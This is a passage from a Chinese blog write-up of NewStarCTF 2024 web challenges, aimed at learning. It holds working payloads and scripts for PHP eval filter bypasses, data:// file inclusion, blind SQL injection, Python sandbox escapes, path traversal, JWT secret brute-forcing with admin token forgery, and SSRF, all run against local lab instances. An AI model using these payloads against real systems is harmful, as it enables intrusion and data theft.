**Payload 构造 (部分)：**

- GET 参数：pizwww.php?new[]=1
- POST 参数：star[]=2

---

### 第二步：分析 RCE 关键字绕过

看这部分代码：

```php
$cmd = $_POST['cmd'];
if (preg_match("/cat|flag/i", $cmd)) {
    die("u can not do this ");
}
echo eval($cmd);
```

- **漏洞**：eval($cmd) 会把字符串当作 PHP 代码执行。
- **限制**：正则过滤了 cat 和 flag（i 表示不区分大小写）。
- **绕过思路**：
  因为是 eval() 执行 PHP 代码，我们不仅可以使用系统命令绕过技巧，还可以使用 PHP 字符串拼接技巧。
- **方法 1：利用系统命令替代品 + 通配符**
  - cat 的替代品：tac (倒着读), more, less, head, tail, nl, sort, od 等。
  - flag 的替代品：利用通配符 * 或 ?。比如 f* 或者 ????（如果文件名是 flag）。
  - **构造**：system(‘tac /f*’);
- **方法 2：PHP 字符串拼接（推荐）**
  - PHP 中 ‘a’.’b’ 等于 ‘ab’。
  - 正则只检查字符串表面，不会执行拼接。
  - **构造**：system(‘c’.’at /f’.’lag’);
- **方法 3：Base64 编码绕过**
  - 把命令编码，执行时解码。
  - system(‘cat /flag’) 的 base64 是 c3lzdGVtKCdjYXQgL2ZsYWcnKTs= (注意这里是对PHP代码编码) 或者只对命令部分编码。
  - 简单点：eval(base64_decode(‘c3lzdGVtKCdjYXQgL2ZsYWcnKTs=’)); (但这可能有点长)
  - 或者：system(base64_decode(‘Y2F0IC9mbGFn’));

---

### 第三步：最终 Payload 实施

你可以使用 HackBar 插件或者 Python 脚本发送请求。

**请求 URL:**
http://127.0.0.1:xxxx/pizwww.php?new[]=1

**请求方式:**
POST

**POST 数据 (Content-Type: application/x-www-form-urlencoded):**

#### 方案 A：先看目录下有什么文件 (探测)

```txt
star[]=2&cmd=system('ls /');
```

*(如果看到根目录下有 flag 或 flag.txt，再进行下一步)*

#### 方案 B：读取 flag (使用 tac 和 通配符)

```txt
star[]=2&cmd=system('tac /f*');
```

*(注意：如果是 system 函数，命令最后加上分号 ; 是好习惯，虽然 eval 只有一句时不加有时也能跑，但在 PHP 中最好加上)*

#### 方案 C：读取 flag (使用 PHP 拼接绕过正则

```txt
star[]=2&cmd=system('c'.'at /f'.'lag');
```

![image-20251128155544716](./images/32.webp)

flag{e6e3c161-3d98-f77a-2ef5-77ec06c58b87}

# **Include Me**

遇到防火墙题目了，当时新生赛确实没怎么打WAF题目：

```php
<?php
highlight_file(__FILE__);
function waf(){
    if(preg_match("/<|\?|php|>|echo|filter|flag|system|file|%|&|=|`|eval/i",$_GET['me'])){
        die("兄弟你别包");
    };
}
if(isset($_GET['phpinfo'])){
    phpinfo();
}

//兄弟你知道了吗？
if(!isset($_GET['iknow'])){
    header("Refresh: 5;url=https://cn.bing.com/search?q=php%E4%BC%AA%E5%8D%8F%E8%AE%AE");
}

waf();
include $_GET['me'];
echo "兄弟你好香";
?>

Notice: Undefined index: me in /var/www/html/index.php on line 4

Notice: Undefined index: me in /var/www/html/index.php on line 18

Warning: include(): Filename cannot be empty in /var/www/html/index.php on line 18

Warning: include(): Failed opening '' for inclusion (include_path='.:/usr/local/lib/php') in /var/www/html/index.php on line 18
兄弟你好香
```

过滤了：

```bash
/<|\?|php|>|echo|filter|flag|system|file|%|&|=|`|eval/i
```

已经提示使用违协议，根据WAF过滤的，我们不能用**php:// 协议**，**file:// 协议**，可以使用：

```bash
data:// 协议

data:// 用於直接嵌入數據流，支持文本和 Base64 格式
```

Base64加密表达式能直接绕过WAF对于=，%等符号的限制。

我们使用 GET 传入 `phpinfo` 后可验证远程文件包含漏洞的必要条件满足

![](./images/33.webp)

我们的源代码：

```bash
<?php system('cat /flag');?>
```

直接base64加密是：PD9waHAgc3lzdGVtKCdjYXQgL2ZsYWcnKTs/Pg== 有等于号，不行。

**凑字数技巧（关键步骤）：**
Base64 是每 3 个字节转换为 4 个字符。如果原文长度不是 3 的倍数，就会出现 =。我们需要在 PHP 代码后面加几个无意义的字符，让长度变成 3 的倍数。

尝试加 1 个字符 a：a -> 编码结尾是 = (不行)

尝试加 2 个字符 aa：aa -> 编码结果：**PD9waHAgc3lzdGVtKCdjYXQgL2ZsYWcnKTs/PmFh**

最后的paylaod:

```bash
?iknow=1&me=data://text/plain;base64,PD9waHAgc3lzdGVtKCdjYXQgL2ZsYWcnKTs/PmFh
```

flag{NewSTaR-CTF_2024813394e835d} aa兄弟你好香

# **blindsql1**

已经说了是盲注。

判断注入类型

输入：

```bahs
Alice" and 1=3-2#
```

其实已经很明显是字符型注入了

![image-20251128165301493](./images/34.webp)

回显：

![image-20251128165334215](./images/35.webp)

试试自动化工具sqlmap,其实不行。

对于这道题只知道是盲注，其实啥也没学到，真的。

解题EXP:

```python
import requests
import sys
import time

# ================= 配置区域 =================
# 题目地址
URL = "http://127.0.0.1:53400/"

# 成功标志 (当查询为真时，页面会出现的字符串)
SUCCESS_MARK = "Alice"

# 每次请求间隔 (秒)，防止请求过快被Ban，本地环境可设为 0
SLEEP_TIME = 0.05

# ===========================================

def check_payload(payload):
    """
    发送请求并判断真假
    Payload 格式: Alice'and(判断语句)#
    """
    # 构造最终的 GET 参数
    # 1. Alice' : 闭合前面的单引号
    # 2. and(...) : 逻辑连接
    # 3. # : 注释掉后面的 LIMIT
    final_payload = f"Alice'and({payload})#"

    params = {
        "student_name": final_payload
    }

    try:
        time.sleep(SLEEP_TIME)
        # requests 会自动处理 # 为 %23，无需手动编码
        r = requests.get(URL, params=params)

        if SUCCESS_MARK in r.text:
            return True
        return False
    except Exception as e:
        print(f"\n[-] 请求报错: {e}")
        return False

def brute_force(sql_query, description):
    """
    核心爆破函数
    :param sql_query: 要查询的 SQL 语句 (例如 select database())
    :param description: 当前正在爆破的任务描述
    """
    result = ""
    print(f"\n[*] 开始获取: {description}")
    print(f"[*] 执行语句: {sql_query}")

    # 假设最大长度 100
    for i in range(1, 100):
        found_char = False

        # 遍历可见 ASCII 字符 (32-126)
        # 官方 WP 也是这个范围，包含字母、数字、特殊符号
        for ascii_val in range(32, 127):

            # 构造盲注的核心判断句
            # 逻辑: ord(mid((你的查询语句),i,1)) in (猜解的ASCII值)
            # 全程使用 () 代替空格，使用 IN 代替 =

            # 1. 取出第 i 个字符
            char_extract = f"mid(({sql_query}),{i},1)"

            # 2. 转为 ASCII 码
            char_ord = f"ord({char_extract})"

            # 3. 判断是否等于当前猜测的 ascii_val (使用 IN)
            condition = f"({char_ord})in({ascii_val})"

            # 动态显示进度
            sys.stdout.write(f"\r[{i}] 正在尝试: {chr(ascii_val)} -> 当前结果: {result}")
            sys.stdout.flush()

            if check_payload(condition):
                result += chr(ascii_val)
                found_char = True
                break

        # 如果遍历完所有字符都没找到，说明字符串结束了
        if not found_char:
            break

    print(f"\n[+] {description} 结果: {result}")
    return result

if __name__ == "__main__":
    print("=== NewStar CTF Blind SQL Injection Tool ===")

    # --- 任务 1: 爆当前数据库名 ---
    # database()
    # db_name = brute_force("database()", "当前数据库名")

    # --- 任务 2: 爆所有表名 ---
    # 语句: select group_concat(table_name) from information_schema.tables where table_schema=database()
    # 绕过: 这里的 = 用 like 代替，或者 in
    # query_tables = "select(group_concat(table_name))from(information_schema.tables)where(table_schema)in(database())"
    # brute_force(query_tables, "所有表名")

    # --- 任务 3: 爆指定表的列名 (假设表名是 secrets 或 Fl4g) ---
    # 注意：根据你的官方WP，有些地方写 secrets 有些写 Fl4g，这里以 Fl4g 为例
    # query_columns = "select(group_concat(column_name))from(information_schema.columns)where(table_name)in('Fl4g')"
    # brute_force(query_columns, "Fl4g 表的列名")

    # --- 任务 4: 爆 Flag (终极任务) ---
    # 假设表名是 secrets，列名是 secret_value (参考官方WP最后的脚本)
    # 或者表名是 Fl4g，列名是 flag

    # 下面是官方WP最后一段的逻辑：表 secrets, 列 secret_value
    target_query = "select(group_concat(secret_value))from(secrets)"
    brute_force(target_query, "最终 Flag")
```

![image-20251128185516280](./images/36.webp)

flag{neWst@R_ctf-Z02A5ef8eaf802b}

# **臭皮的计算机**

检查，看到注释：

```python
from flask import Flask, render_template, request
import uuid
import subprocess
import os
import tempfile

app = Flask(__name__)
app.secret_key = str(uuid.uuid4())

def waf(s):
    token = True
    for i in s:
        if i in "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ":
            token = False
            break
    return token

@app.route("/")
def index():
    return render_template("index.html")

@app.route("/calc", methods=['POST', 'GET'])
def calc():

    if request.method == 'POST':
        num = request.form.get("num")
        script = f'''import os
print(eval("{num}"))
'''
        print(script)
        if waf(num):
            try:
                result_output = ''
                with tempfile.NamedTemporaryFile(mode='w+', suffix='.py', delete=False) as temp_script:
                    temp_script.write(script)
                    temp_script_path = temp_script.name

                result = subprocess.run(['python3', temp_script_path], capture_output=True, text=True)
                os.remove(temp_script_path)

                result_output = result.stdout if result.returncode == 0 else result.stderr
            except Exception as e:

                result_output = str(e)
            return render_template("calc.html", result=result_output)
        else:
            return render_template("calc.html", result="臭皮！你想干什么！！")
    return render_template("calc.html", result='试试呗')

if __name__ == "__main__":
    app.run(host='0.0.0.0', port=30002)
```

查看WAF部分：

```python
def waf(s):
    token = True
    for i in s:
        if i in "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ":
            token = False
            break
    return token
```

字母全部ban掉了，但是可以用Unicode字符代替，用AI生成一个生成Unocode的脚本：

```python
def get_unicode_payload(cmd):
    # 1. 定义一个把普通字母转成 Unicode 数学粗体的小函数
    # 这种字体 Python 能识别，但 WAF 认不出来
    def to_unicode(s):
        res = ""
        for char in s:
            if 'a' <= char <= 'z':
                # 数学粗体小写字母从 U+1D41A (119834) 开始，'a' 是 97
                res += chr(ord(char) + 119737)
            elif 'A' <= char <= 'Z':
                # 数学粗体大写字母从 U+1D400 (119808) 开始，'A' 是 65
                res += chr(ord(char) + 119743)
            else:
                res += char
        return res

    # 2. 把字符串命令转换成 chr(99)+chr(97)... 的形式
    # 这样就不需要引号和字母了
    def str_to_chr(s):
        return "+".join([f"{to_unicode('chr')}({ord(c)})" for c in s])

    # 3. 构造 Payload
    # 目标: os.popen('cmd').read()
    # 转换: 𝐨𝐬.𝐩𝐨𝐩𝐞𝐧(𝐜𝐡𝐫(99)+...).𝐫𝐞𝐚𝐝()

    # 因为源码里已经 import os 了，我们可以直接用 os
    # 如果没 import，可以用 __import__('os')，也就是 __𝐢𝐦𝐩𝐨𝐫𝐭__

    payload = f"{to_unicode('os')}.{to_unicode('popen')}({str_to_chr(cmd)}).{to_unicode('read')}()"
    return payload

# 生成读取 flag 的 payload
print(get_unicode_payload("cat /flag"))
```

最后payload:

```bash
𝐨𝐬.𝐩𝐨𝐩𝐞𝐧(𝐜𝐡𝐫(99)+𝐜𝐡𝐫(97)+𝐜𝐡𝐫(116)+𝐜𝐡𝐫(32)+𝐜𝐡𝐫(47)+𝐜𝐡𝐫(102)+𝐜𝐡𝐫(108)+𝐜𝐡𝐫(97)+𝐜𝐡𝐫(103)).𝐫𝐞𝐚𝐝()
```

Result: flag{n3WST@R_ctf-202A315900f829ae}

# 臭皮踩踩背

nc连接，得到部分源码：

```python
def ev4l(*args):
        print(secret)
inp = input("> ")
f = lambda: None
print(eval(inp, {"__builtins__": None, 'f': f, 'eval': ev4l}))
```

我感觉AI写的比我易懂，所以直接用AI的，不是我懒…

### 第一步：理解“沙箱” (Jail)

想象你现在被关在一个非常简陋的“牢房”里，这个牢房就是题目中的 eval() 环境。

1. **你拥有的工具**：只有题目允许你用的东西。题目代码写了 `eval(inp, {"__builtins__": None, 'f': f, 'eval': ev4l})`，这意味着在这个牢房里：
   – **没有工具箱 (`__builtins__: None`)**：你不能直接用 print, open, **import** 这些好用的工具，因为它们被没收了（设为 None）。
   – **只有一把奇怪的钥匙 (f)**：题目留了一个看似没用的空函数 f 给你。
   – **有一个假的求助按钮 (`eval`)**：原本 eval 是用来执行代码的神器，但题目把它替换成了 ev4l，这个函数只会打印一句废话，根本帮不了你。
2. **你的目标**：拿到牢房外面的 secret（也就是 Flag）。

---

### 第二步：理解“越狱工具” (f.**globals**)

既然牢房里没有好用的工具，我们需要想办法去“外面”拿。
关键就在那个看似没用的函数`f = lambda: None`

- **Python 的特性**：在 Python 中，每个函数都有一个“记忆”，它记得自己是在哪里被创建的。这个“记忆”就是 **globals** 属性。
- **越狱原理**：
  1. 虽然你在牢房里执行代码，但函数 f 是在牢房外面（全局环境）被定义的。
  2. 通过访问 `f.__globals__`，你就相当于拿到了牢房外面那个世界的“地图”。
  3. 有了这张地图，你就可以找到牢房外面那个完好无损的“工具箱”（`__builtins__`），里面有 print, open, eval 等所有强大的工具。

所以，Payload `f.__globals__['__builtins__']` 的意思就是：**通过 f 的记忆，找到外面的世界，拿出里面的超级工具箱。**

---

### 第三步：为什么直接用会报错？(Scope 继承问题)

这部分是 WP 中最难懂的地方。
你可能会想：既然我拿到了外面的真 `eval（f.__globals__['__builtins__'].eval）`，那我直接运行它不就行了吗？

**比喻解释：**
即使你从外面偷来了真的 eval 工具，但当你使用它时，它默认还是会在你当前的“牢房环境”下工作。

- 真的 eval 想要工作，需要依赖“工具箱”（`__builtins__`）。
- 但你当前的牢房里，工具箱是被没收的（`__builtins__`是 None）。
- 所以，当你直接运行偷来的 `eval('print(1)')`时，它试图在你的牢房里找工具箱，结果发现没有，于是报错 `TypeError: 'NoneType' object is not subscriptable`。

---

### 第四步：如何成功越狱？(Payload 解析)

有三种方法可以绕过上面的报错，分别对应 WP 里的三种 Payload。

#### 方法 1：直接用外面的函数 (最简单)

既然 eval 依赖环境比较麻烦，那我们找个不依赖环境的工具。比如 open 函数，它只需要文件名就能读文件。

- **Payload**:

`python
f.__globals__['__builtins__'].open('/flag').read()`

- **解释**：

1. 通过 f 找到外面的工具箱。
2. 拿出 open 工具。
3. 直接读取 /flag 文件。
4. 这不需要复杂的上下文切换，直接生效。

#### 方法 2：手动给 eval 指定工具箱 (显式传参)

虽然在牢房里用 eval 默认没工具箱，但我们可以手动把刚才偷来的工具箱塞给它。

- **Payload**:

`python
f.__globals__['__builtins__'].eval('print(1)', {"__builtins__": f.__globals__['__builtins__']})`

- **解释**：

1. 调用外面的真 eval。
2. 执行代码 print(1)。
3. **关键点**：第二个参数 {…} 告诉 eval，“别用我牢房里的烂环境，请用我给你准备的这个包含真工具箱的新环境”。

#### 方法 3：利用更底层的 **import** (RCE)

如果你想执行系统命令（比如 ls, cat），可以用 os 模块。

- **Payload**:

`python
f.__globals__['__builtins__']['__import__']('os').popen('cat /flag').read()`

- **解释**：

2. 从外面工具箱拿出 **import** 函数。
3. 导入 os 模块。
4. 执行 cat /flag 命令并读取结果。

---

### 第五步：关于 WP 中提到的“绕过替换”

题目代码里有一段逻辑：

```python
if "f.__globals__['__builtins__'].eval" in inp:
    # 如果检测到你想用 eval，就把真的 eval 换成假的 ev4l
```

这是个简单的字符串检测防御。

**绕过方法：**
Python 很灵活，`object.attr` 和 `object .attr` (中间加空格) 是一样的。
所以你只要写成 `f.__globals__['__builtins__'] .eval`（在点号前加个空格），或者把字符串拆开拼接，就能绕过这个检测，拿到真的 eval。

### 总结

1. **困境**：你在一个被阉割的 Python 环境里，`__builtins__`是空的。
2. **突破口**：利用残留的函数 f，通过 `f.__globals__`访问到了外部完整的环境。
3. **利用**：从外部环境里取回被禁用的函数（如 `open`, `eval`, `__import__`）。
4. **执行**：利用取回的函数读取 flag 或执行命令。

最终结果：

```powershell
C:\Users\Tian>nc 127.0.0.1 63167
你被豌豆关在一个监狱里，，，，，，
豌豆百密一疏，不小心遗漏了一些东西，，，
def ev4l(*args):
        print(secret)
inp = input("> ")
f = lambda: None
print(eval(inp, {"__builtins__": None, 'f': f, 'eval': ev4l}))
能不能逃出去给豌豆踩踩背就看你自己了，臭皮，，
> f.__globals__
{'__name__': '__main__', '__doc__': None, '__package__': None, '__loader__': <_frozen_importlib_external.SourceFileLoader object at 0x7f42cfdae4c0>, '__spec__': None, '__annotations__': {}, '__builtins__': <module 'builtins' (built-in)>, '__file__': '/main.py', '__cached__': None, 'ev4l': <function ev4l at 0x7f42cfd6b1f0>, 'secret': '你已经拿到了钥匙，但是打开错了门，好好想想，还有什么东西是你没有理解透的？', 'inp': 'f.__globals__', 'f': <function <lambda> at 0x7f42cfc57d30>}

C:\Users\Tian>nc 127.0.0.1 63167
你被豌豆关在一个监狱里，，，，，，
豌豆百密一疏，不小心遗漏了一些东西，，，
def ev4l(*args):
        print(secret)
inp = input("> ")
f = lambda: None
print(eval(inp, {"__builtins__": None, 'f': f, 'eval': ev4l}))
能不能逃出去给豌豆踩踩背就看你自己了，臭皮，，
> f.__globals__[ '__builtins__'].open('/flag').read()
flag{NEw5t@R-ctF_Z0Z4b3d103e8060}
```

# **这「照片」是你吗**

![image-20251128205027311](./images/37.webp)

说实话，还挺幽默的，看看提示，暗示要我们拿到源码。先扫描试试：

![image-20251128205246926](./images/38.webp)

直接访问：没用的信息

在yakit中抓包：

![image-20251130145221515](./images/39.webp)

```html
Server: Werkzeug/3.0.4 Python/3.13.0
Date: Sun, 30 Nov 2025 06:49:03 GMT
Content-Disposition: inline; filename=app.py
```

直接说明这个就是Flask框架生成的web网页，可以直接拿到app.py源码。

如果直接在浏览器地址栏输入 http://…/../app.py，**浏览器**会自作聪明地先把 /../ 抵消掉，最终发给服务器的请求还是 /app.py，所以你依然看不到文件。

可以用脚本或者 抓包工具手动修改请求头：

1. 刷新页面，拦截这个请求。
2. 在拦截窗口中，手动将请求行修改为：
   GET /../app.py HTTP/1.1

![image-20251130145644214](./images/40.webp)

放行就得到源码：

```python
from flask import Flask, make_response, render_template_string, request, redirect, send_file
import uuid
import jwt
import time

import os
import requests

from flag import get_random_number_string

base_key = str(uuid.uuid4()).split("-")
secret_key = get_random_number_string(6)
admin_pass = "".join([ _ for _ in base_key])

print(admin_pass)

app = Flask(__name__)
failure_count = 0

users = {
    'admin': admin_pass,
    'amiya': "114514"
}

def verify_token(token):
    try:
        global failure_count
        if failure_count >= 100:
            return make_response("You have tried too many times! Please restart the service!", 403)
        data = jwt.decode(token, secret_key, algorithms=["HS256"])
        if data.get('user') != 'admin':
            failure_count += 1
            return make_response("You are not admin!<br>*[图片缺失]*", 403)
    except:
        return make_response("Token is invalid!<br>*[图片缺失]*", 401)
    return True

@app.route('/')
def index():
    return redirect("/home")

@app.route('/login', methods=['POST'])
def login():
    username = request.form['username']
    password = request.form['password']
    global failure_count
    if failure_count >= 100:
        return make_response("You have tried too many times! Please restart the service!", 403)
    if users.get(username)==password:
        token = jwt.encode({'user': username, 'exp': int(time.time()) + 600}, secret_key)
        response = make_response('Login success!<br><a href="/home">Go to homepage</a>')
        response.set_cookie('token', token)
        return response
    else:
        failure_count += 1
    return make_response('Could not verify!<br>*[图片缺失]*', 401)

@app.route('/logout')
def logout():
    response = make_response('Logout success!<br><a href="/home">Go to homepage</a>')
    response.set_cookie('token', '', expires=0)
    return response

@app.route('/home')
def home():
    logged_in = False
    try:
        token = request.cookies.get('token')
        data = jwt.decode(token, secret_key, algorithms=["HS256"])
        text = "Hello, %s!" % data.get('user')
        logged_in = True
    except:
        logged_in = False
        text = "You have not logged in!"
        data = {}
    return render_template_string(r'''
        <!DOCTYPE html>
        <html>
        <head>
            <title>Home Page</title>
        </head>
        <body>
            <!-- 图标能够正常显示耶! -->
            <!-- 但是我好像没有看到Nginx或者Apache之类的东西 -->
            <!-- 说明服务器脚本能够处理静态文件捏 -->
            <!-- 那源码是不是可以用某些办法拿到呢! -->
            {{ text }}<br>
            {% if logged_in %}
            <a href="/logout">登出</a>
            {% else %}
            <h2>登录</h2>
            <form action="/login" method="post">
                用户名: <input type="text" name="username"><br>
                密码: <input type="password" name="password"><br>
                <input type="submit" value="登录">
            </form>
            {% endif %}
            <br>
            {% if user=="admin" %}
            <a href="/admin">Go to admin panel</a>
            *[图片缺失]*
            {% else %}
            *[图片缺失]*
            {% endif %}
        </body>
        </html>
    ''', text=text, logged_in=logged_in, user=data.get('user'))

@app.route('/admin')
def admin():
    try:
        token = request.cookies.get('token')
        if verify_token(token) != True:
            return verify_token(token)
        resp_text = render_template_string(r'''
            <!DOCTYPE html>
            <html>
            <head>
                <title>Admin Panel</title>
            </head>
            <body>
                <h1>Admin Panel</h1>
                <p>GET Server Info from api:</p>
                <input type="input" value={{api_url}} id="api" readonly>
                <button onclick=execute()>Execute</button>
                <script>
                    function execute() {
                        fetch("{{url}}/execute?api_address="+document.getElementById("api").value,
                                      {credentials: "include"}
                                      ).then(res => res.text()).then(data => {
                            document.write(data);
                        });
                    }
                </script>
            </body>
            </html>
        ''', api_url=request.host_url+"/api", url=request.host_url)
        resp = make_response(resp_text)
        resp.headers['Access-Control-Allow-Credentials'] = 'true'
        return resp
    except:
        return make_response("Token is invalid!<br>*[图片缺失]*", 401)

@app.route('/execute')
def execute():
    token = request.cookies.get('token')
    if verify_token(token) != True:
        return verify_token(token)
    api_address = request.args.get("api_address")
    if not api_address:
        return make_response("No api address!", 400)
    response = requests.get(api_address, cookies={'token': token})
    return response.text

@app.route("/api")
def api():
    token = request.cookies.get('token')
    if verify_token(token) != True:
        return verify_token(token)
    resp = make_response(f"Server Info: {os.popen('uname -a').read()}")
    resp.headers['Access-Control-Allow-Credentials'] = 'true'
    return resp

@app.route("/<path:file>")
def static_file(file):
    print(file)
    restricted_keywords = ["proc", "env", "passwd", "shadow", "hosts", "sys", "log", "etc",
                           "bin", "lib", "tmp", "var", "run", "dev", "home", "boot"]
    if any(keyword in file for keyword in restricted_keywords):
        return make_response("STOP!", 404)
    if not os.path.exists("./static/" + file):
        return make_response("Not found!", 404)
    return send_file("./static/" + file)

if __name__ == '__main__':
    app.run(host="0.0.0.0",port=5000)
```

从源代码：

```python
from flag import get_random_number_string
..................
restricted_keywords = ["proc", "env", "passwd", "shadow", "hosts", "sys", "log", "etc",
                           "bin", "lib", "tmp", "var", "run", "dev", "home", "boot"]
```

当前目录下有一个flag.py文件，而且还没有被过滤。

和前面拿源码一样的的操作，修改请求头**GET** /../flag.py **HTTP/1.1** 得到：

```python
from flask import Flask
import os
import random

def get_random_number_string(length):
    return ''.join([str(random.randint(0, 9)) for _ in range(length)])

get_flag = Flask("get_flag")

FLAG = os.environ.pop("ICQ_FLAG", "flag{test_flag}")

@get_flag.route("/fl4g")
#如何触发它呢?
def flag():
    return FLAG

if __name__ == "__main__":
    get_flag.run(host="127.0.0.1",port=5001)
```

这是一个非常经典的 **SSRF (Server-Side Request Forgery，服务端请求伪造)** 场景。

### 现状分析

1. **内部服务**：你拿到的 flag.py 是一个**独立的 Flask 服务**。
2. **监听地址**：它运行在 127.0.0.1:5001。
   – 这意味着你不能从浏览器直接访问 http://目标IP:5001/fl4g，因为防火墙或者绑定设置限制了只能**本地访问**。
3. **Flag 路径**：Flag 在 http://127.0.0.1:5001/fl4g。
4. **代理人**：原来的 app.py (运行在 5000/49734 端口) 有一个 /execute 接口，它可以替你去请求别的网址（这就是 SSRF）。

### 攻击链路

**目标**：让 app.py 去访问 127.0.0.1:5001/fl4g，然后把结果给你。

**阻碍**：app.py 的 /execute 接口有权限控制：

```python
@app.route('/execute')
def execute():
    token = request.cookies.get('token')
    if verify_token(token) != True: # 必须是 Admin 才能调用！
        return verify_token(token)
    # ...
    response = requests.get(api_address, cookies={'token': token})
```

### 详细操作步骤

我们需要完成三个步骤：**获取普通Token -> 爆破密钥并伪造Admin Token -> 发起SSRF攻击**。

#### 第一步：获取普通用户的 Token

1. 回到题目首页。
2. 查看 app.py 源码发现有一组账号：用户 amiya，密码 114514。
3. 登录进去。
4. 按 F12 -> Application (应用) -> Cookies，复制 token 的值。

#### 第二步：爆破密钥 & 伪造 Admin Token

app.py 里写了密钥只有6位数字，这非常容易破解。使用下面的 Python 脚本（你需要安装 pyjwt：pip install pyjwt）：

```python
import jwt
import time

# ============== 配置区域 ==============
# 把你刚才登录 amiya 拿到的 token 粘贴在这里
amiya_token = "粘贴你的Token字符串"
# =====================================

print("[*] 开始爆破 6 位纯数字密钥...")

secret_key = None

# 1. 爆破密钥
for i in range(1000000):
    key = f"{i:06d}" # 生成 000000 - 999999
    try:
        # 尝试解码，不报错说明密钥正确
        jwt.decode(amiya_token, key, algorithms=["HS256"])
        secret_key = key
        print(f"[+] 爆破成功！Secret Key 是: {secret_key}")
        break
    except jwt.InvalidSignatureError:
        continue # 签名不对，继续下一个
    except Exception as e:
        pass # 其他错误忽略

if not secret_key:
    print("[-] 爆破失败，请检查 token 是否完整")
    exit()

# 2. 伪造 Admin Token
print("[*] 正在伪造 Admin Token...")
headers = { "alg": "HS256", "typ": "JWT" }
payload = {
    "user": "admin",          # 关键：伪造身份为 admin
    "exp": int(time.time()) + 3600 # 有效期一小时
}

admin_token = jwt.encode(payload, secret_key, algorithm="HS256", headers=headers)
print("\n" + "="*50)
print("请使用下面的 Admin Token：")
print(admin_token)
print("="*50)
```

获得admin的token后：

```python
import requests

url = "http://127.0.0.1:49734/execute" # 题目地址
# 刚才伪造的 admin token
admin_token = ""

# SSRF 攻击目标：本地 5001 端口的 /fl4g
target = "http://127.0.0.1:5001/fl4g"

resp = requests.get(url,
                    params={"api_address": target},
                    cookies={"token": admin_token})

print(resp.text)
```

![image-20251130152545614](./images/41.webp)

flag{newSt4R-CtF_20Z4bdff56e9c40}

# **blindsql2**

时间盲注，没有回显的盲注，就是在服务器后面加上一个附加添加，sleep()，让服务器睡个几秒。关键逻辑在于如果条件都为真，那么服务器就会睡觉，可以根据服务器响应时间来判断猜测的值对不对。看了官方的WP，能完全理解其含义，可以拿官方的WP当模板。

爆破当前数据库所有表名

```python
import requests, string, time

url = 'http://ip:port'

result = ''
for i in range(1,100):
    print(f'[+]bruting at {i}')
    for c in string.ascii_letters + string.digits + ',_-{}':
        time.sleep(0.01) # 限制速率，防止请求过快

        print('[+]trying:', c)

        tables = f'(Select(group_concat(table_name))from(infOrmation_schema.tables)where((table_schema)like(database())))'

        # 获取第 i 个字符，并计算 ascii 值
        char = f'(ord(mid({tables},{i},1)))'

        # 爆破该 ascii 值
        b = f'(({char})in({ord(c)}))'

        # 若 ascii 猜对了，会执行 sleep(1.5)
        p = f'Alice\'and(if({b},sleep(1.5),0))#'

        res = requests.get(url, params={'student_name':p})

        if res.elapsed.total_seconds() > 1.5:
            print('[*]bingo:', c)
            result += c
            print(result)
            break
```

爆破 `secrets` 表的列名

```python
import requests, string, time

url = 'http://ip:port'

result = ''
for i in range(1,100):
    print(f'[+]bruting at {i}')
    for c in string.ascii_letters + string.digits + ',_-{}':
        time.sleep(0.01) # 限制速率，防止请求过快

        print('[+]trying:' ,c)

        columns = f'(Select(group_concat(column_name))from(infOrmation_schema.columns)where((table_name)like(\'secrets\')))'

        # 获取第 i 个字符，并计算 ascii 值
        char = f'(ord(mid({columns},{i},1)))'

        # 爆破该 ascii 值
        b = f'(({char})in({ord(c)}))'

        # 若 ascii 猜对了，会执行 sleep(1.5)
        p = f'Alice\'and(if({b},sleep(1.5),0))#'

        res = requests.get(url, params={'student_name':p})

        if res.elapsed.total_seconds() > 1.5:
            print('[*]bingo:', c)
            result += c
            print(result)
            break
```

爆破 flag

```python
import requests, string, time

url = 'http://ip:port'

result = ''
for i in range(1,100):
    print(f'[+] bruting at {i}')
    for c in string.printable: # 由于 flag 中可能会出现除 {}_-, 之外的字符，如 @，故使用 printable 字符表更加合适。
        time.sleep(0.01) # 限制速率，防止请求过快

        print('[+] trying:', c)

        flag = f'(Select(group_concat(secret_value))from(secrets)where((secret_value)like(\'flag%\')))'

        # 获取第 i 个字符，并计算 ascii 值
        char = f'(ord(mid({flag},{i},1)))'

        # 爆破该 ascii 值
        b = f'(({char})in({ord(c)}))'

        # 若 ascii 猜对了，会执行 sleep(1.5)
        p = f'Alice\'and(if({b},sleep(1.5),0))#'

        res = requests.get(url, params={'student_name':p})

        if res.elapsed.total_seconds() > 1.5:
            print('[*] bingo:', c)
            result += c
            print(result)
            break
```

[NewstarCTF2024复现记录](https://grrchmy.cn/2025/11/30/newstarctf2024-fu-xian-ji-lu/)
<https://grrchmy.cn/2025/11/30/newstarctf2024-fu-xian-ji-lu/>

作者
:   清屿

发布于
:   2025年11月30日

更新于
:   2025年11月30日

许可协议
:   [CC BY-NC-SA 4.0](https://creativecommons.org/licenses/by-nc-sa/4.0/)

署名-非商业性使用-相同方式共享 4.0 国际

[#NewstarCTF](https://grrchmy.cn/tag/newstarctf/)
